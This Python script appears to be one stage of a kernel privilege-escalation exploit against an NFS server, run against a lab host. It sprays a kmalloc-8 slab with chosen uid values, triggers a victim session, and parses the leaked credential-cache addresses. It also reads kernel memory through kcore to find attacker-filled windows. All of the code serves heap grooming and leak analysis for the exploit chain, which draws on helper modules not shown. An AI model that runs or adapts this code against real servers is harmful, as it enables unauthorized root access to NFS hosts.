#!/usr/bin/env python3
"""blocked-target census with the victim's uids taken from a pre-sprayed
kmalloc-8 slab (fresh uid_base), so its leaked cache gis lie in a page we
filled.  kcore instrumentation only."""
import os,sys,struct,time
HOST="10.0.3.50"; PORT=2049
os.environ["TF_KC"]="1"; os.environ.setdefault("TF_QUIET","1")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, zf_exploit3 as Z, chain2 as C2
K=T.KCX
UB=int(os.environ.get("UB","100000"))
_orig=Z.make_ident
def mk(index, tag=None, nslots=Z.SLOTS_PER_PAGE, ngids=Z.NGIDS):
    return Z.Ident(tag if tag is not None else "v%02d"%index,
                   Z.GID_BASE0+Z.GID_STRIDE*index, nslots=nslots, ngids=ngids,
                   uid_base=UB)
Z.make_ident=mk
ch=T._new_chain()
try:
    ch.fill96(why="run2")
    sid=T.build_victim(ch,None,index=91)
    offmap,blob,info=T.wire_map(ch,sid)
    ch.map_offsets(sid,offmap)
    ot=info["anchor_off"]
    print("map",len(offmap),"anchor",hex(ot),"sid",sid.hex(),flush=True)
    wire={}
    for idx,oj in sorted(offmap.items(),key=lambda kv:kv[1]):
        if oj<=ot: continue
        r=T.parse_rec(blob or b"",ot,oj)
        if r and r["gi"] and r["flavor"]==1: wire[idx]=(r["gi"],r["uid"])
    print("wire creds",len(wire),flush=True)
    gis=[g for g,u in wire.values()]
    print("aligned64",sum(g%64==0 for g in gis),"/",len(gis),flush=True)
    # all-gi run inside a page starting at each leaked address
    def pagerun(pg):
        raw=K.read(pg,0x1000); good=[]
        for o in range(0,0x1000,8):
            u,n=struct.unpack_from("<iI",raw,o)
            good.append(1<=u<=30 and n==0)
        best=0; span=None; run=0; st=None
        for j,v in enumerate(good):
            if v:
                run+=1
                if run==1: st=j*8
                if run>best: best=run; span=(st,j*8+8)
            else: run=0
        return sum(good),best,span
    pgs={}
    for g,u in wire.values(): pgs.setdefault(g&~0xFFF,[]).append((g,u))
    print("pages",len(pgs),flush=True)
    cand=[]
    for pg,lst in sorted(pgs.items(),key=lambda kv:-len(kv[1]))[:4]:
        n,best,span=pagerun(pg)
        print("page %#x leaked=%d gi_like=%d best_run=%d span=%s"%(pg,len(lst),n,best,span),flush=True)
        for g,u in sorted(lst):
            off=g&0xFFF
            if off<=0xF00 and all(1<=struct.unpack_from("<iI",K.read(g+8*i,8))[0]<=30 and struct.unpack_from("<iI",K.read(g+8*i,8))[1]==0 for i in range(16)):
                cand.append((g,u,pg))
    print("candidate 16-chunk windows:",[(hex(g),u,hex(pg)) for g,u,pg in cand[:5]],flush=True)
    T.rec("run2_census",sid=sid.hex(),ub=UB,wire=len(wire),
          pages={hex(p):len(v) for p,v in pgs.items()},
          cand=[hex(g) for g,u,p in cand])
except Exception as e:
    import traceback; traceback.print_exc()
